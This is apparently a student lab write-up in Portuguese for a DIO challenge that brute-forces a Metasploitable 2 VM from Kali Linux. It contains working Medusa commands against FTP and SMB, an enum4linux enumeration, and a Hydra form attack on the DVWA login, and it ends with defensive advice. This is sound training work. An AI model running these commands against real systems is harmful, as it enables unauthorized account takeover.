# Testes de Força Bruta no Kali Linux (Medusa e Hydra)

Projeto prático feito para o desafio da DIO usando duas máquinas virtuais no VirtualBox para testar ataques de força bruta em serviços de rede e aplicação web.

## O que tem aqui

- `users.txt` — lista de usuários usada nos testes.
- `passwords.txt` — lista de senhas usada nos testes.
- `/Imagens` — prints dos comandos que rodei no terminal.

---

## Como montei o laboratório

Coloquei o **Kali Linux** (`jose@kali`) e o **Metasploitable 2** (`192.168.56.101`) no VirtualBox usando rede **Host-Only**, assim os testes ficam isolados só entre as duas máquinas virtuais sem mexer na minha rede real.

Antes de começar os ataques, rodei o Nmap para confirmar se as portas que eu ia testar estavam abertas:

```bash
nmap -sV -p 21,80,445 192.168.56.101
```

![Scan Nmap](Imagens/01-nmap.jpg)

---

## Listas de usuários e senhas

Em vez de usar listas gigantes como a `rockyou.txt` (que ia demorar muito para rodar), criei dois arquivos simples com alguns nomes comuns e as senhas padrão do laboratório:

- `users.txt`: `admin`, `root`, `msfadmin`, `user`, `teste`
- `passwords.txt`: `123456`, `password`, `admin`, `msfadmin`, `12345`

---

## Testes realizados

### 1. Força bruta no FTP (Porta 21)

Com a porta 21 aberta no Metasploitable, rodei o Medusa apontando para o módulo `ftp` usando as duas listas:

```bash
medusa -h 192.168.56.101 -U users.txt -P passwords.txt -M ftp -t 4
```

Ele achou o usuário `msfadmin` e a senha `msfadmin`. Depois entrei pelo comando `ftp 192.168.56.101` no próprio terminal para confirmar que o login funcionava mesmo.

![Teste FTP](Imagens/02-medusa-ftp.jpg)

---

### 2. Enumeração e Password Spraying no SMB (Porta 445)

Aqui a ideia foi primeiro descobrir quais usuários existiam no compartilhamento SMB usando o `enum4linux`:

```bash
enum4linux -U 192.168.56.101 | grep "user:\["
```

Depois usei o Medusa com o módulo `smbnt` testando uma senha só (`-p msfadmin`) contra a lista de usuários:

```bash
medusa -h 192.168.56.101 -U users.txt -p msfadmin -M smbnt
```

Ele confirmou o acesso `msfadmin:msfadmin` no compartilhamento `ADMIN$`.

![Teste SMB](Imagens/03-medusa-smb.jpg)

---

### 3. Força bruta na tela de login do DVWA (Porta 80)

No teste web, usei o **DVWA** rodando no Metasploitable (`http://192.168.56`).

Como a versão 2.3 do Medusa que veio no meu Kali deu aviso de método inválido (`Invalid method`) para formulários web e acabou dando falso positivo em todas as senhas, adaptei essa etapa usando o **Hydra** direto na página de login (`/dvwa/login.php`):

```bash
hydra -L users.txt -P passwords.txt 192.168.56.101 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
```

O Hydra testou as 25 combinações e encontrou o login `admin` com a senha `password`.

![Teste DVWA](Imagens/04-dvwa-hydra.jpg)

---

## Como evitar esses ataques na prática

Nos três serviços deu para rodar várias tentativas seguidas sem nenhum bloqueio. Em um servidor real, algumas coisas básicas já resolveriam isso:

- **Bloquear tentativas repetidas:** Usar ferramentas como o **Fail2Ban** no Linux para bloquear o IP temporariamente depois de errar a senha algumas vezes.
- **Não usar FTP comum:** O FTP manda a senha sem criptografia pela rede; o ideal é trocar por **SFTP** e bloquear consultas anônimas no **SMB**.
- **Senhas fortes e verificação em duas etapas (MFA):** Evitar senhas simples ou padrão de fábrica e ativar MFA onde der.
- **Proteger formulários web:** Colocar **CAPTCHA** depois de algumas falhas no login para travar scripts automatizados.

---

## O que aprendi

Deu para entender bem na prática como funciona o fluxo de um teste: primeiro mapear o alvo (Nmap e `enum4linux`) para saber o que está rodando, depois testar as credenciais e saber trocar de ferramenta (como passar do Medusa para o Hydra no teste web) quando algo não se comporta como esperado.
